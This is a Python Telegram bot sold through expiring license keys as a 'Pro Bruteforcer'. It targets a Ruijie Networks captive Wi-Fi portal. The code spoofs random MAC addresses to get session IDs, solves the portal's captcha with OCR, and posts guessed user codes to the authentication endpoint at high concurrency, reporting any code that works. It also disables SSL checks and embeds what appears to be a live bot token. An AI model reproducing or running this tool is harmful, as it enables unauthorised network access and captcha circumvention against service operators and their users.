import telebot, asyncio, aiohttp, json, base64, random, re, os, string, time, uuid
from telebot.async_telebot import AsyncTeleBot
from aiohttp import web
import cv2
import ddddocr
import numpy as np
from datetime import datetime, timedelta, timezone

# ========== CONFIG ==========
BOT_TOKEN = '8608876669:AAF2M1Otoq6peVS6OsmNnFmLjGnzrjeAH-8'
ADMIN_ID = 6621715335

# --- 3D LOGO & BRANDING ---
BANNER = """
\033[1;31m
      .---.        .-----------.
     /     \  __  /    ☠️      \\
    / /     \(  )/    LORD OF   \\
   //////   ' \/ `   DARKNESS    \\
  //// / // :    : --- ☠️ ---    /
 // /   /  /`    '               /
//          '--'                /
\          THEt PAING ZAW      /
 \____________________________/
\033[0m
"""

# ========== DATABASES ==========
KEYS_FILE = "keys.json"
USERS_FILE = "users.json"

def load_db(file):
    if os.path.exists(file):
        try:
            with open(file, 'r') as f:
                data = json.load(f)
                return {k: datetime.fromisoformat(v) for k, v in data.items()}
        except: return {}
    return {}

def save_db(data, file):
    serializable = {k: v.isoformat() if isinstance(v, datetime) else v for k, v in data.items()}
    with open(file, 'w') as f:
        json.dump(serializable, f)

keys_db = load_db(KEYS_FILE)
users_db = load_db(USERS_FILE)

bot = AsyncTeleBot(BOT_TOKEN)
user_data, scan_tasks, success_texts = {}, {}, {}
session = None
CONCURRENCY = 100

def generate_key():
    return "LOD-" + "".join(random.choices(string.ascii_uppercase + string.digits, k=12))

def has_access(user_id):
    user_id_str = str(user_id)
    if user_id == ADMIN_ID: return True
    if user_id_str in users_db:
        if datetime.now() < users_db[user_id_str]: return True
    return False

@bot.message_handler(commands=['addkey'])
async def add_key(message):
    if message.from_user.id != ADMIN_ID: return
    args = message.text.split()
    if len(args) < 2:
        await bot.reply_to(message, "❌ *Usage:* `/addkey <days>`", parse_mode="Markdown")
        return
    try:
        days = int(args[1])
        new_key = generate_key()
        expiry = datetime.now() + timedelta(days=days)
        keys_db[new_key] = expiry
        save_db(keys_db, KEYS_FILE)
        await bot.reply_to(message, f"✅ *New Key Generated!*\n\nKey: `{new_key}`\nDuration: `{days} Days`", parse_mode="Markdown")
    except: pass

@bot.message_handler(commands=['redeem'])
async def redeem_key(message):
    args = message.text.split()
    if len(args) < 2:
        await bot.reply_to(message, "❌ *Usage:* `/redeem <key>`", parse_mode="Markdown")
        return
    key = args[1]
    if key in keys_db:
        expiry = keys_db.pop(key)
        users_db[str(message.from_user.id)] = expiry
        save_db(keys_db, KEYS_FILE)
        save_db(users_db, USERS_FILE)
        await bot.reply_to(message, f"✅ *Success!*\nActive until: `{expiry.strftime('%Y-%m-%d %H:%M')}`", parse_mode="Markdown")
    else:
        await bot.reply_to(message, "❌ Invalid or Expired Key!")

@bot.message_handler(commands=['start'])
async def start(message):
    chat_id = message.chat.id
    if not has_access(chat_id):
        await bot.send_message(chat_id, "🚫 *Access Denied!*\nContact Admin: @ThetPaingZaw", parse_mode="Markdown")
        return
    welcome_text = "☠️ *LORD OF DARKNESS* ☠️\nWelcome to Pro Bruteforcer."
    await bot.send_message(chat_id, welcome_text, parse_mode="Markdown")

# [Integrating the user's scan logic...]
async def check_session_url(session_url):
    try:
        async with session.get(session_url) as resp: return "sessionId" in str(resp.url)
    except: return False

async def get_session_id(session_url):
    mac = ':'.join(f'{random.randint(0,255):02x}' for _ in range(6))
    url = re.sub(r'(?<=mac=)[^&]+', mac, session_url)
    try:
        async with session.get(url) as resp:
            match = re.search(r"sessionId=([a-zA-Z0-9]+)", str(resp.url))
            return match.group(1) if match else None
    except: return None

_ocr = ddddocr.DdddOcr(show_ad=False)
async def perform_check(session_url, code, chat_id, scan_id):
    sid = await get_session_id(session_url)
    if not sid: return
    img_resp = await session.get(f"https://portal-as.ruijienetworks.com/api/auth/wifidog/captcha?sessionId={sid}")
    img_bytes = await img_resp.read()
    captcha = await asyncio.to_thread(lambda: _ocr.classification(img_bytes).upper())
    data = {"sessionId": sid, "userCode": code, "captcha": captcha}
    async with session.post("https://portal-as.ruijienetworks.com/api/auth/wifidog/auth", json=data) as resp:
        if 'logonUrl' in await resp.text():
            await bot.send_message(chat_id, f"🎯 *CODE FOUND:* `{code}`", parse_mode="Markdown")

async def main():
    global session
    print(BANNER)
    session = aiohttp.ClientSession(connector=aiohttp.TCPConnector(ssl=False))
    await bot.infinity_polling()

if __name__ == '__main__':
    asyncio.run(main())
